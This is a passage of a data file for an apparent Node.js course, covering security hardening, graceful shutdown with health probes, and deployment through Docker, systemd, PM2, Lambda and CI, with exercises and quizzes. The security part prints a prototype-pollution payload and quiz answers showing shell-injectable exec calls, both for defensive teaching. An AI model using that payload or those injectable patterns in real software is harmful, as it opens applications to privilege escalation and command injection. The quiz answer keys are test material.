          p: '<ul><li><b>Run as non-root.</b> Official Node images include a <code>node</code> user: add <code>USER node</code> to your Dockerfile. Then a remote-code-execution bug can’t rewrite your app or install tools.</li><li><b>Stay on a supported LTS</b> (Node 24 or 22 today) and apply minor/patch releases promptly — security releases are announced on the Node.js blog. End-of-life lines (Node 20 and older) get no fixes.</li><li><b>Never expose the inspector.</b> <code>--inspect=0.0.0.0</code> in production gives anyone on the network a full remote shell.</li><li><b>Don’t leak internals.</b> Generic error messages to clients; details go to logs. Remove <code>X-Powered-By</code>.</li><li><b>Least privilege everywhere</b>: the DB user only needs its own tables; the cloud role only needs its own bucket.</li></ul>',
        },
      ],
      gotchas: [
        '<code>path.join(base, userInput)</code> does not stop traversal. Resolve and check the prefix, including the trailing separator.',
        'An <code>npm audit</code> report full of “moderate” issues in dev-only tooling is noise; a single critical one in a runtime dependency is not. Read the path, don’t just run <code>npm audit fix --force</code> (it can install breaking majors).',
        '<code>exec()</code> and <code>spawn(..., { shell: true })</code> both go through a shell. Escaping by hand is fragile; pass an args array instead.',
        'Rate limiting by IP behind a load balancer without <code>trust proxy</code> limits the load balancer’s IP — i.e. everyone at once. Trusting <i>all</i> forwarded headers lets attackers spoof IPs.',
        'The permission model is a seat belt: it does not defend against malicious dependencies, and on Node 24 it does not restrict network access.',
        'A regex that is fine on 20-character input can hang for seconds on 50 characters. Length limits before matching are a cheap, effective guard.',
      ],
      tryit: [
        { task: 'Fix the naive <code>merge()</code> from the prototype pollution section so the attack no longer works, and prove it.', sol: `const BAD = new Set(['__proto__', 'constructor', 'prototype']);
function merge(target, source) {
  for (const key of Object.keys(source)) {
    if (BAD.has(key)) continue;
    if (typeof source[key] === 'object' && source[key] !== null) {
      target[key] ??= {};
      merge(target[key], source[key]);
    } else {
      target[key] = source[key];
    }
  }
  return target;
}
merge({}, JSON.parse('{"__proto__": {"isAdmin": true}}'));
console.log({}.isAdmin); // undefined` },
        { task: 'Write a route handler that streams <code>/downloads/:name</code> from a <code>files/</code> folder and returns 400 for any traversal attempt.', hint: 'Reuse <code>safeJoin</code>; use <code>fs.createReadStream</code>.', sol: `import path from 'node:path';
import { createReadStream } from 'node:fs';

const BASE = path.resolve('files');
app.get('/downloads/:name', (req, res) => {
  const full = path.resolve(BASE, req.params.name);
  if (!full.startsWith(BASE + path.sep)) return res.status(400).send('bad path');
  createReadStream(full)
    .on('error', () => res.status(404).end())
    .pipe(res);
});`, lang: 'mjs' },
        { task: 'Add a CI step that fails the build if any high or critical vulnerability is reported, and installs without running install scripts.', sol: `npm ci --ignore-scripts
npm audit --audit-level=high`, lang: 'sh' },
        { task: 'Run a script with the permission model so it may only read <code>./config</code> and write to <code>./logs</code>. Check what <code>process.permission.has(\'fs.write\', \'./tmp\')</code> returns.', sol: `node --permission --allow-fs-read=./config --allow-fs-write=./logs app.mjs
# inside app.mjs:
#   console.log(process.permission.has('fs.write', './logs'));  // true
#   console.log(process.permission.has('fs.write', './tmp'));   // false`, lang: 'sh' },
      ],
      quiz: [
        { q: 'Which call is safe from shell injection when <code>file</code> comes from a user?', opts: ['execFile(\'gzip\', [file])', 'exec(`gzip ${file}`)', 'spawn(`gzip ${file}`, { shell: true })', 'exec(\'gzip \' + JSON.stringify(file))'], a: 0, why: '<code>execFile</code> without a shell passes the argument straight to the program; no shell ever parses it.' },
        { q: 'What makes SSRF especially dangerous in the cloud?', opts: ['It is slower', 'It bypasses HTTPS', 'It only affects browsers', 'The server can reach internal-only endpoints such as the metadata service that hands out credentials'], a: 3, why: 'Your server is inside the network; an attacker can make it request <code>169.254.169.254</code>, localhost services or internal APIs.' },
        { q: 'After <code>merge({}, JSON.parse(\'{"__proto__":{"isAdmin":true}}\'))</code> with a naive merge, what is <code>({}).isAdmin</code>?', opts: ['undefined', 'false', 'true', 'It throws'], a: 2, why: 'The merge walked into <code>Object.prototype</code>, so every plain object now inherits <code>isAdmin: true</code>.' },
        { q: 'Why use <code>npm ci</code> instead of <code>npm install</code> in CI and Docker builds?', opts: ['It is the only command that runs tests', 'It installs exactly what the lockfile says and fails if it disagrees with package.json', 'It skips all dependencies', 'It updates packages to the latest versions'], a: 1, why: 'Reproducible installs: <code>npm ci</code> never rewrites the lockfile and deletes any existing <code>node_modules</code> first.' },
        { q: 'What does the Node.js permission model guarantee?', opts: ['That trusted code can’t accidentally use resources (fs, child processes, workers…) you did not grant', 'Complete sandboxing of malicious packages', 'Encryption of all files', 'Automatic CVE patching'], a: 0, why: 'The docs describe it as a seat belt for trusted code. It is not a defence against malicious code.' },
        { q: 'A regex like <code>/^(\\w+\\s?)+$/</code> on user input is risky mainly because…', opts: ['It is not Unicode-aware', 'Nested quantifiers can cause catastrophic backtracking that blocks the event loop', 'Regexes are slow to compile', 'It leaks memory'], a: 1, why: 'Catastrophic backtracking can take exponential time; in Node that freezes every request on the process (ReDoS).' },
      ],
      keywords: ['OWASP Top 10', 'SQL injection', 'execFile', 'path traversal', 'SSRF', 'prototype pollution', 'ReDoS', 'helmet', 'rate limiting', 'npm ci', 'provenance', 'permission model'],
      docs: [
        ['Node.js security best practices', 'https://nodejs.org/en/learn/getting-started/security-best-practices'],
        ['Node.js Permissions', 'https://nodejs.org/api/permissions.html'],
        ['OWASP Top Ten', 'https://owasp.org/www-project-top-ten/'],
        ['Express security best practices', 'https://expressjs.com/en/advanced/best-practice-security.html'],
        ['npm: generating provenance statements', 'https://docs.npmjs.com/generating-provenance-statements'],
        ['helmet', 'https://github.com/helmetjs/helmet'],
      ],
      related: ['auth', 'config', 'child-process', 'blocking-loop', 'npm-basics'],
    },

    // ───────────────────────────── graceful-shutdown ─────────────────────────────

    {
      id: 'graceful-shutdown',
      stage: 'prod',
      level: 2,
      e: '🛑',
      title: 'Graceful shutdown & health checks',
      one: 'When the platform asks your process to stop, finish what you started — stop taking new work, drain in-flight requests, close pools — and tell the load balancer the truth about whether you can serve.',
      why: 'Every deploy, autoscale-down and node rotation kills your processes. Without graceful shutdown, each one drops in-flight requests (users see 502s), leaves half-written jobs, and leaks database connections. Without honest health checks, the load balancer keeps sending traffic to a pod that is shutting down or stuck. Get this right once and deploys become invisible to users.',
      analogy: { e: '🍽️', t: 'A restaurant closing for the night flips the sign to “Closed” (readiness fails), stops seating new guests (server.close), lets the people already eating finish (drain), then turns off the ovens and locks up (close DB, exit). It does not throw diners out mid-meal — unless they are still there at 2 a.m. (the hard timeout).' },
      sections: [
        {
          h: 'How your process gets stopped',
          p: '<p>Docker, Kubernetes, systemd, PM2 and Cloud Run all stop a process the same way:</p><ol><li>Send <b>SIGTERM</b> — “please stop”.</li><li>Wait a <b>grace period</b>: 10 s for <code>docker stop</code>, 30 s by default in Kubernetes (<code>terminationGracePeriodSeconds</code>), 10 s on Cloud Run.</li><li>Send <b>SIGKILL</b> — instant death, no cleanup possible.</li></ol><p>By default Node has no SIGTERM handler, so it dies immediately (exit code 143 = 128 + 15, the signal number). In-flight requests are cut off. Your job is to handle SIGTERM and finish <b>well inside</b> the grace period. Locally, Ctrl+C sends <b>SIGINT</b>; handle it the same way.</p>',
          code: `// What a process with NO SIGTERM handler does when it is asked to stop
import { spawnSync } from 'node:child_process';

const child = spawnSync(process.execPath, [
  '-e', "setInterval(() => {}, 1000); process.kill(process.pid, 'SIGTERM')",
]);
console.log('killed by:', child.signal, '| exit code:', child.status);
// A shell reports this as exit code 143 (128 + 15, SIGTERM's number)`,
          lang: 'mjs',
          out: `killed by: SIGTERM | exit code: null`,
        },
        {
          h: 'server.close() and keep-alive connections',
          p: '<p><code>server.close(callback)</code> stops the server from <b>accepting new connections</b>. Requests already being processed keep running, and the callback fires once every connection has closed.</p><p>The catch is <b>HTTP keep-alive</b>: browsers, load balancers and <code>fetch</code> keep idle connections open for reuse. An idle socket would keep <code>close()</code> waiting. Node helps:</p><ul><li><code>server.closeIdleConnections()</code> — close sockets that have no request in progress. Since Node 19, <code>server.close()</code> does this for you as well.</li><li>After a response on a closing server, Node closes that connection instead of keeping it alive, so busy sockets drain on their own.</li><li><code>server.closeAllConnections()</code> — close <b>everything</b>, including sockets mid-request. Use it only as the last resort when the deadline is near.</li></ul>',
          code: `// The shape of an HTTP drain
server.close(() => console.log('all connections closed'));  // 1. no new connections
server.closeIdleConnections();                             // 2. drop idle keep-alive sockets

setTimeout(() => server.closeAllConnections(), 8_000).unref(); // 3. last resort near the deadline`,
          tip: 'Frameworks wrap the same server: <code>app.listen()</code> in Express returns a <code>http.Server</code>; in Fastify call <code>await fastify.close()</code>, which also runs <code>onClose</code> hooks for your plugins.',
        },
        {
          h: 'A complete graceful shutdown',
          p: '<p>The full pattern: a <b>guard</b> so a second signal doesn’t start a second shutdown, a <b>readiness flag</b>, a <b>hard timeout</b> that is <code>unref()</code>’d (so it can’t keep the process alive by itself), the HTTP drain, then everything else. This example even shuts itself down mid-request to prove the in-flight request still completes.</p>',
          code: `// shutdown.mjs — graceful shutdown for a plain node:http server
import http from 'node:http';
import { setTimeout as sleep } from 'node:timers/promises';

let shuttingDown = false;

const server = http.createServer(async (req, res) => {
  if (req.url === '/readyz') {
    // readiness: tell the load balancer to stop sending us traffic while draining
    res.writeHead(shuttingDown ? 503 : 200).end(shuttingDown ? 'draining' : 'ready');
    return;
  }
  if (req.url === '/healthz') { res.end('ok'); return; } // liveness: is the process alive?
  await sleep(300); // simulate a slow DB query
  res.end('order saved\\n');
});

// Stand-in for a real pg.Pool / Redis client / queue worker
const db = { async end() { await sleep(50); console.log('db pool closed'); } };

async function shutdown(signal) {
  if (shuttingDown) return;         // a second signal must not start a second shutdown
  shuttingDown = true;
  console.log(\`\${signal} received, draining...\`);

  // Hard deadline: if draining hangs, exit anyway (before Kubernetes sends SIGKILL)
  const killTimer = setTimeout(() => {
    console.error('drain timed out, forcing exit');
    process.exit(1);
  }, 10_000);
  killTimer.unref();                // the timer itself must not keep the process alive

  // 1. stop accepting new connections; the callback fires when in-flight requests finish
  const closed = new Promise((resolve) => server.close(resolve));
  server.closeIdleConnections();    // drop idle keep-alive sockets now
  await closed;
  console.log('http server closed');

  // 2. close everything else, in reverse order of startup
  await db.end();

  console.log('bye');
  process.exitCode = 0;             // let the event loop empty out naturally
}

process.on('SIGTERM', () => shutdown('SIGTERM'));
process.on('SIGINT', () => shutdown('SIGINT'));   // Ctrl+C locally

server.listen(3000, async () => {
  console.log('listening on 3000');

  // --- demo: start a slow request, then ask ourselves to shut down mid-request
  const pending = fetch('http://localhost:3000/orders', { method: 'POST' }).then((r) => r.text());
  await sleep(50);
  process.kill(process.pid, 'SIGTERM');
  console.log('in-flight request got:', (await pending).trim());
});`,
          lang: 'mjs',
          out: `listening on 3000
SIGTERM received, draining...
in-flight request got: order saved
http server closed
db pool closed
bye`,
          tip: 'Prefer <code>process.exitCode = 0</code> and letting the loop empty over calling <code>process.exit()</code> right away: <code>exit()</code> can cut off log lines still being flushed to stdout. If the process doesn’t exit on its own, something is still open — that is a bug worth finding (try <code>process.getActiveResourcesInfo()</code>).',
        },
        {
          h: 'Closing everything else',
          p: '<p>Shut down in <b>reverse order of startup</b>: stop the things that create new work first, and the things that work depends on last.</p><ol><li>Fail readiness so the load balancer stops routing to you.</li><li>Stop accepting work: <code>server.close()</code>, stop consuming from queues (BullMQ <code>await worker.close()</code> waits for active jobs), stop cron timers.</li><li>Wait for in-flight requests and jobs to finish.</li><li>Flush buffers: loggers, metrics, OpenTelemetry (<code>await sdk.shutdown()</code>).</li><li>Close connections: <code>await pool.end()</code> (pg), <code>await redis.quit()</code>, Kafka/AMQP clients.</li></ol><p>A tiny registry keeps this tidy as the app grows:</p>',
          code: `// lifecycle.mjs — register cleanup as you start things; run in reverse on shutdown
const closers = [];
export function onShutdown(name, fn) { closers.push({ name, fn }); }

export async function runShutdown(logger = console) {
  for (const { name, fn } of closers.reverse()) {
    try {
      await fn();
      logger.info(\`closed \${name}\`);
    } catch (err) {
      logger.error(\`failed to close \${name}: \${err.message}\`); // keep going: close the rest
    }
  }
}

// server.mjs
// const pool = new pg.Pool();          onShutdown('postgres', () => pool.end());
// const redis = new Redis(url);        onShutdown('redis', () => redis.quit());
// const worker = new Worker(...);      onShutdown('email worker', () => worker.close());
// const server = app.listen(port);     onShutdown('http', () => new Promise((r) => server.close(r)));`,
          lang: 'mjs',
        },
        {
          h: 'Liveness vs readiness probes',
          p: '<p>Orchestrators ask your app two different questions. Mixing them up causes outages.</p><table class="cmp-table"><tr><th></th><th>Liveness (<code>/healthz</code>)</th><th>Readiness (<code>/readyz</code>)</th></tr><tr><td>Question</td><td>“Is this process hopelessly stuck?”</td><td>“Should I send traffic here right now?”</td></tr><tr><td>On failure</td><td>The container is <b>restarted</b></td><td>The pod is <b>removed from load balancing</b> (not restarted)</td></tr><tr><td>Should check</td><td>Only the process itself: can the event loop answer?</td><td>Startup finished, not draining, critical deps reachable</td></tr><tr><td>Must not</td><td>Check the database — a DB blip would restart <i>every</i> pod at once</td><td>Be so strict that a single slow dependency takes out the whole fleet</td></tr></table><p>A <b>startup probe</b> gives slow-booting apps time before liveness kicks in. Keep all probe handlers fast and cheap; a liveness endpoint that times out because the event loop is blocked is doing its job.</p>',
          code: `# Kubernetes Deployment (excerpt)
spec:
  terminationGracePeriodSeconds: 30
  containers:
    - name: orders-api
      image: registry.example.com/orders-api:1.42.0
      ports: [{ containerPort: 3000 }]
      startupProbe:
        httpGet: { path: /healthz, port: 3000 }
        periodSeconds: 2
        failureThreshold: 30      # up to 60 s to boot
      livenessProbe:
        httpGet: { path: /healthz, port: 3000 }
        periodSeconds: 10
        failureThreshold: 3
      readinessProbe:
        httpGet: { path: /readyz, port: 3000 }
        periodSeconds: 5
        failureThreshold: 2
      lifecycle:
        preStop:
          exec: { command: ["sleep", "5"] }   # see next section`,
          lang: 'yaml',
        },
        {
          h: 'The Kubernetes endpoint race',
          p: '<p>When Kubernetes deletes a pod, two things happen <b>in parallel</b>: the kubelet sends SIGTERM, and the control plane removes the pod from Service endpoints and load balancers. The removal takes a few seconds to spread. If your app closes its server the instant SIGTERM arrives, requests still routed to it get <b>connection refused</b>.</p><p>Fix: wait a few seconds before closing. Either a <code>preStop</code> hook (<code>sleep 5</code>, or the native <code>sleep</code> action in newer Kubernetes versions), or in your SIGTERM handler: flip readiness to failing, <code>await sleep(5000)</code>, then <code>server.close()</code>. The preStop time counts against <code>terminationGracePeriodSeconds</code>, so budget: preStop + drain + cleanup &lt; grace period.</p>',
          tip: 'Distroless images have no <code>sleep</code> binary; do the delay inside Node instead.',
        },
        {
          h: 'The PID 1 problem in Docker',
          p: '<p>Inside a container, your start command runs as <b>PID 1</b>, which Linux treats specially: signals with no handler are <b>ignored</b> instead of killing it, and PID 1 is expected to reap zombie child processes. Common mistakes:</p><ul><li><code>CMD npm start</code> — npm becomes PID 1 and runs your script through a shell. Signal forwarding is unreliable, it adds memory, and your SIGTERM handler may never run. <code>docker stop</code> then hangs for 10 s and SIGKILLs.</li><li><code>CMD node server.js</code> (shell form, no brackets) — <code>/bin/sh -c</code> becomes PID 1 and doesn’t forward SIGTERM.</li></ul><p>Do this instead: <b>exec form</b> calling <code>node</code> directly, and handle SIGTERM yourself. If your app spawns child processes (or you just want a safety net), add a tiny init: <code>docker run --init</code> uses tini; for Kubernetes, install <code>tini</code> in the image.</p>',
          code: `# ❌ npm as PID 1, signals get lost
# CMD npm start
# ❌ shell form: /bin/sh is PID 1
# CMD node server.js

# ✅ node directly, exec form
CMD ["node", "server.js"]

# ✅ with a minimal init that forwards signals and reaps zombies
RUN apt-get update && apt-get install -y --no-install-recommends tini && rm -rf /var/lib/apt/lists/*
ENTRYPOINT ["/usr/bin/tini", "--"]
CMD ["node", "server.js"]`,
          lang: 'dockerfile',
        },
        {
          h: 'Crashes are shutdowns too',
          p: '<p>An <code>uncaughtException</code> or unhandled rejection means your process is in an <b>unknown state</b>. Since Node 15, an unhandled rejection crashes the process by default — good. Don’t “keep running” after one: log it, try a short best-effort cleanup, and exit non-zero so the orchestrator starts a fresh process.</p>',
          code: `process.on('uncaughtException', (err) => {
  console.error({ err }, 'uncaught exception — exiting');
  shutdown('uncaughtException').finally(() => process.exit(1));
  setTimeout(() => process.exit(1), 3_000).unref(); // never hang on a broken process
});

process.on('unhandledRejection', (reason) => {
  throw reason;   // turn it into an uncaughtException (same handling as above)
});`,
          tip: 'Run several replicas. A crash-and-restart of one process is a non-event when the others keep serving.',
        },
      ],
      gotchas: [
        '<code>CMD npm start</code> in a Dockerfile is the classic reason “my SIGTERM handler never runs” and every deploy takes 10–30 extra seconds.',
        'A liveness probe that checks the database turns a 20-second DB blip into a restart storm across every pod.',
        'Forgetting <code>.unref()</code> on the hard-timeout timer keeps the process alive for the full timeout even after a clean drain.',
        '<code>server.close()</code> alone, on Node versions before 19, waits forever on idle keep-alive sockets. Call <code>closeIdleConnections()</code> explicitly to be safe.',
        'Long-lived connections (WebSockets, SSE) never finish by themselves. Tell clients to reconnect (close with a “going away” code) as part of shutdown.',
        'If preStop sleep + drain + cleanup exceeds the grace period, Kubernetes SIGKILLs you mid-cleanup. Set <code>terminationGracePeriodSeconds</code> to match.',
      ],
      tryit: [
        { task: 'Run <code>shutdown.mjs</code>, then from another terminal send <code>kill -TERM &lt;pid&gt;</code> while a <code>curl localhost:3000/slow</code> is running. Confirm the curl still gets its response.', sol: `node shutdown.mjs &          # remove the self-kill demo block first
curl -s localhost:3000/slow &
kill -TERM %1                # the curl still prints "order saved"`, lang: 'sh' },
        { task: 'Make <code>/readyz</code> also return 503 until startup is complete (DB connected, caches warmed).', sol: `let ready = false;
let shuttingDown = false;
// after DB connect + warm-up:
//   ready = true;
function readyz(req, res) {
  const ok = ready && !shuttingDown;
  res.writeHead(ok ? 200 : 503).end(ok ? 'ready' : 'not ready');
}` },
        { task: 'Add a 5-second “let the load balancer catch up” delay to the shutdown function before <code>server.close()</code>, without blocking the event loop.', sol: `import { setTimeout as sleep } from 'node:timers/promises';

async function shutdown(signal) {
  if (shuttingDown) return;
  shuttingDown = true;          // /readyz now returns 503
  await sleep(5_000);           // endpoints/LB stop routing to us
  await new Promise((r) => server.close(r));
  await pool.end();
}`, lang: 'mjs' },
        { task: 'Write a one-line Dockerfile change that makes <code>docker stop</code> on your image take well under 10 seconds.', sol: `# replace: CMD npm start
CMD ["node", "server.js"]`, lang: 'dockerfile' },
      ],
      quiz: [
        { q: 'What does <code>server.close()</code> do?', opts: ['Kills all sockets immediately', 'Pauses the event loop', 'Sends SIGTERM to the process', 'Stops accepting new connections; the callback runs when existing ones have closed'], a: 3, why: 'It stops the listener; in-flight requests continue. Use closeIdleConnections / closeAllConnections to deal with lingering sockets.' },
        { q: 'A readiness probe fails. What does Kubernetes do?', opts: ['Restarts the container', 'Deletes the Deployment', 'Stops routing Service traffic to that pod until it passes again', 'Nothing'], a: 2, why: 'Readiness controls load balancing. Liveness failures restart the container.' },
        { q: 'Why is <code>CMD npm start</code> a problem in Docker?', opts: ['npm is not installed in node images', 'npm becomes PID 1 and may not forward SIGTERM, so your handler never runs and the container is SIGKILLed', 'It installs devDependencies', 'It disables the event loop'], a: 1, why: 'Run <code>node</code> directly in exec form (or behind tini) so the signal reaches your process.' },
        { q: 'Why must the hard-timeout timer be <code>unref()</code>’d?', opts: ['So it doesn’t keep the process alive after everything else has closed cleanly', 'So it fires sooner', 'So it runs on a worker thread', 'unref() makes it more accurate'], a: 0, why: 'A ref’d 10-second timer would hold the process open for 10 seconds even after a perfect drain.' },
        { q: 'Which check belongs in a <b>liveness</b> endpoint?', opts: ['A database query', 'A call to a third-party API', 'Just answering quickly from the process itself', 'A full end-to-end order test'], a: 2, why: 'Liveness should only detect a stuck process. Dependency checks there cause restart storms when a dependency blips.' },
        { q: 'With no SIGTERM handler, what exit code does a shell report after the process gets SIGTERM?', opts: ['0', '1', '143', '137'], a: 2, why: '128 + 15 (SIGTERM) = 143. 137 is 128 + 9, i.e. SIGKILL.' },
      ],
      keywords: ['SIGTERM', 'SIGKILL', 'grace period', 'server.close', 'closeIdleConnections', 'closeAllConnections', 'draining', 'liveness probe', 'readiness probe', 'preStop', 'PID 1', 'tini'],
      docs: [
        ['http: server.close()', 'https://nodejs.org/api/http.html#serverclosecallback'],
        ['http: server.closeIdleConnections()', 'https://nodejs.org/api/http.html#servercloseidleconnections'],
        ['process: signal events', 'https://nodejs.org/api/process.html#signal-events'],
        ['Docker Node.js best practices', 'https://github.com/nodejs/docker-node/blob/main/docs/BestPractices.md'],
        ['tini', 'https://github.com/krallin/tini'],
      ],
      related: ['deploy', 'http-server', 'process-env', 'observability', 'async-errors'],
    },

    // ───────────────────────────── deploy ─────────────────────────────

    {
      id: 'deploy',
      stage: 'prod',
      level: 2,
      e: '🚢',
      title: 'Deploying Node',
      one: 'Package your app as a small, non-root, reproducible artifact (usually a Docker image), run it under something that restarts it, and ship it through an automated pipeline.',
      why: '“It works on my laptop” is not a deployment. A sloppy image can be 1.5 GB, run as root, ship your <code>.env</code> and devDependencies, and ignore SIGTERM. A good one is a few hundred MB, starts in a second, and behaves identically on every platform. The same principles apply whether you deploy to Kubernetes, a VM, or a serverless function.',
      analogy: { e: '📦', t: 'Deploying is like shipping furniture flat-packed. You build it in the workshop (build stage), pack only the parts and the manual into a sturdy box (runtime image), and the same box can be delivered to any house (platform). Nobody ships the workshop tools along with the table.' },
      sections: [
        {
          h: 'Where Node apps run',
          p: '<table class="cmp-table"><tr><th>Option</th><th>Examples</th><th>You manage</th><th>Good for</th></tr><tr><td><b>Managed containers / PaaS</b></td><td>Cloud Run, Render, Fly.io, Railway, Azure App Service, AWS App Runner / ECS Fargate</td><td>Image (or just code) and config</td><td>Most web apps and APIs — the best default</td></tr><tr><td><b>Kubernetes</b></td><td>EKS, GKE, AKS, self-hosted</td><td>Image, manifests, probes, scaling rules</td><td>Many services, platform teams</td></tr><tr><td><b>VMs</b></td><td>EC2, Droplets, bare metal + systemd or PM2</td><td>OS patches, Node install, process manager, proxy</td><td>Simple setups, special hardware, full control</td></tr><tr><td><b>Serverless functions</b></td><td>AWS Lambda, Google Cloud Functions, Azure Functions</td><td>Just the handler</td><td>Spiky or event-driven work, glue code</td></tr></table><p>Whatever you choose, the app should be <b>stateless</b>, configured by env vars, log to stdout, handle SIGTERM, and expose a health endpoint.</p>',
        },
        {
          h: 'A production Dockerfile',
          p: '<p>A <b>multi-stage</b> build compiles with all dependencies in one stage, then copies only what is needed into a clean runtime stage. Copying <code>package*.json</code> before the source means Docker can cache the <code>npm ci</code> layer until dependencies change.</p>',
          code: `# syntax=docker/dockerfile:1

# ---- 1. production dependencies only ----
FROM node:24-slim AS deps
WORKDIR /app
COPY package.json package-lock.json ./
RUN npm ci --omit=dev

# ---- 2. build (TypeScript, bundling) with dev dependencies ----
FROM node:24-slim AS build
WORKDIR /app
COPY package.json package-lock.json ./
RUN npm ci
COPY . .
RUN npm run build

# ---- 3. runtime: small, non-root, no compilers, no dev deps ----
FROM node:24-slim
ENV NODE_ENV=production
WORKDIR /app
COPY --from=deps /app/node_modules ./node_modules
COPY --from=build /app/dist ./dist
COPY package.json ./

USER node
EXPOSE 3000
HEALTHCHECK --interval=30s --timeout=3s --start-period=10s --retries=3 \\
  CMD ["node", "-e", "fetch('http://127.0.0.1:3000/healthz').then(r => process.exit(r.ok ? 0 : 1)).catch(() => process.exit(1))"]
CMD ["node", "dist/server.js"]`,
          lang: 'dockerfile',
          tip: 'Files copied before <code>USER node</code> stay owned by root, so the app can read but not modify its own code — a nice bonus. Pin the base image to at least a major (<code>node:24-slim</code>); stricter teams pin a full version or digest and let Renovate/Dependabot bump it. Note that Kubernetes ignores Docker’s <code>HEALTHCHECK</code>; it uses its own probes.',
        },
        {
          h: 'Base images and .dockerignore',
          p: '<table class="cmp-table"><tr><th>Image</th><th>Size</th><th>Trade-offs</th></tr><tr><td><code>node:24</code></td><td>Large (~1 GB)</td><td>Full Debian with compilers. Fine for build stages, too big to ship.</td></tr><tr><td><code>node:24-slim</code></td><td>Medium</td><td>Debian + glibc, minimal packages. Best default: prebuilt native addons just work.</td></tr><tr><td><code>node:24-alpine</code></td><td>Small</td><td>Uses <b>musl</b> libc. Some native addons need musl builds or compile from source; DNS and performance edge cases differ. Officially “experimental” in Node’s platform support tiers.</td></tr><tr><td>Distroless (e.g. <code>gcr.io/distroless/nodejs24-debian12</code>)</td><td>Small</td><td>No shell or package manager: smallest attack surface, but harder to debug.</td></tr></table><p>A <code>.dockerignore</code> keeps secrets and junk out of the build context — and therefore out of <code>COPY . .</code>:</p>',
          code: `# .dockerignore
node_modules
npm-debug.log*
dist
coverage
.git
.github
.env
.env.*
!.env.example
Dockerfile*
docker-compose*.yml
*.md
.vscode
.idea`,
          lang: 'text',
          tip: 'Without <code>node_modules</code> in <code>.dockerignore</code>, your Mac’s node_modules (with macOS native binaries) can be copied over the Linux ones and crash at startup.',
        },
        {
          h: 'VMs: systemd',
          p: '<p>On a Linux VM, <b>systemd</b> is already there and is an excellent process manager: it starts your app on boot, restarts it on crash, sends SIGTERM then SIGKILL on stop, and collects stdout into the journal. Put nginx or Caddy in front for TLS, and run one service per CPU core (or use the <code>cluster</code> module) if you need more throughput.</p>',
          code: `# /etc/systemd/system/orders-api.service
[Unit]
Description=Orders API
After=network-online.target
Wants=network-online.target

[Service]
Type=simple
User=nodeapp
WorkingDirectory=/srv/orders-api
EnvironmentFile=/etc/orders-api/env
ExecStart=/usr/bin/node /srv/orders-api/dist/server.js
Restart=on-failure
RestartSec=2
KillSignal=SIGTERM
TimeoutStopSec=30
NoNewPrivileges=true

[Install]
WantedBy=multi-user.target

# then:
#   sudo systemctl daemon-reload
#   sudo systemctl enable --now orders-api
#   journalctl -u orders-api -f`,
          lang: 'text',
        },
        {
          h: 'VMs: PM2',
          p: '<p><b>PM2</b> is a popular Node-specific process manager: cluster mode across all cores, zero-downtime <code>reload</code>, log management, memory-based restarts. It is handy on VMs; inside containers you usually don’t need it — the orchestrator already restarts and scales processes.</p>',
          code: `// ecosystem.config.cjs
module.exports = {
  apps: [{
    name: 'orders-api',
    script: './dist/server.js',
    instances: 'max',            // one process per CPU core
    exec_mode: 'cluster',
    env: { NODE_ENV: 'production' },
    max_memory_restart: '500M',  // restart a process that grows past this
    kill_timeout: 10_000,        // ms to wait after SIGINT before SIGKILL (default is short!)
  }],
};

// npm i -g pm2
// pm2 start ecosystem.config.cjs
// pm2 reload orders-api        # rolling restart, no downtime
// pm2 startup && pm2 save      # start on boot`,
          lang: 'js',
          tip: 'PM2 stops processes with <b>SIGINT</b> by default, not SIGTERM, and waits only <code>kill_timeout</code> (1.6 s by default). Handle both signals and raise the timeout.',
        },
        {
          h: 'Serverless: Lambda and cold starts',
          p: '<p>With AWS Lambda (or Google/Azure functions) you deploy a handler; the platform runs it per event and scales to zero. The price is the <b>cold start</b>: the first request to a new instance waits for the runtime to boot and your module to load — often a few hundred ms, more with big bundles.</p><ul><li>Put expensive setup (SDK clients, DB connections, config) <b>outside</b> the handler: it runs once per instance and is reused on warm invocations.</li><li>Keep the bundle small: bundle and tree-shake, import only the AWS SDK v3 clients you use, avoid heavy startup work.</li><li>Use the newest <code>nodejs*.x</code> runtime the provider offers; mitigate cold starts on critical paths with provisioned concurrency.</li><li>Thousands of concurrent instances can exhaust a database’s connections — use a proxy (e.g. RDS Proxy) or an HTTP-based data API.</li><li>There is no long-running server: no in-memory sessions, no background timers after the response.</li></ul>',
          code: `// handler.mjs — AWS Lambda behind API Gateway / function URL
import { DynamoDBClient } from '@aws-sdk/client-dynamodb';
import { DynamoDBDocumentClient, GetCommand } from '@aws-sdk/lib-dynamodb';

// Runs once per cold start, reused by every warm invocation
const db = DynamoDBDocumentClient.from(new DynamoDBClient({}));
const TABLE = process.env.ORDERS_TABLE;

export const handler = async (event) => {
  const id = event.pathParameters?.id;
  if (!id) return { statusCode: 400, body: JSON.stringify({ error: 'missing id' }) };

  const { Item } = await db.send(new GetCommand({ TableName: TABLE, Key: { id } }));
  return Item
    ? { statusCode: 200, headers: { 'content-type': 'application/json' }, body: JSON.stringify(Item) }
    : { statusCode: 404, body: JSON.stringify({ error: 'not found' }) };
};`,
          lang: 'mjs',
        },
        {
          h: 'Platforms: what they expect from you',
          p: '<p>Cloud Run, Render, Fly.io, Railway, Heroku-style platforms and Azure App Service share a contract:</p><ul><li><b>Listen on <code>process.env.PORT</code></b> and on all interfaces (<code>0.0.0.0</code>, or omit the host), not <code>localhost</code> — otherwise the platform’s proxy can’t reach you.</li><li>Expose a health check path and configure it in the platform.</li><li>Log to <b>stdout/stderr</b>; the platform collects it.</li><li>Expect SIGTERM on every deploy and scale-down (Cloud Run gives 10 seconds).</li><li>Store files in object storage (S3, GCS, Azure Blob) — the local disk is ephemeral and not shared between instances.</li></ul>',
          code: `// server.mjs — platform-friendly listen
import http from 'node:http';

const port = Number(process.env.PORT ?? 3000);
const server = http.createServer((req, res) => {
  if (req.url === '/healthz') return res.end('ok');
  res.end('hello from ' + (process.env.APP_ENV ?? 'dev'));
});

server.listen(port, '0.0.0.0', () => console.log(\`listening on \${port}\`));`,
          lang: 'mjs',
        },
        {
          h: 'A CI/CD pipeline',
          p: '<p>Every push should run the same steps, in the same order, on a clean machine: install from the lockfile → lint and type-check → test → audit → build the image → push it with an immutable tag (the git SHA) → deploy to staging → smoke test → promote the <b>same image</b> to production. Fast checks first so failures are cheap.</p>',
          code: `# .github/workflows/ci.yml
name: ci
on: [push, pull_request]

jobs:
  test:
    runs-on: ubuntu-latest
    strategy:
      matrix:
        node: [22, 24]                # test the LTS lines you support
    steps:
      - uses: actions/checkout@v4
      - uses: actions/setup-node@v4
        with:
          node-version: \${{ matrix.node }}
          cache: npm
      - run: npm ci
      - run: npm run lint
      - run: npm test
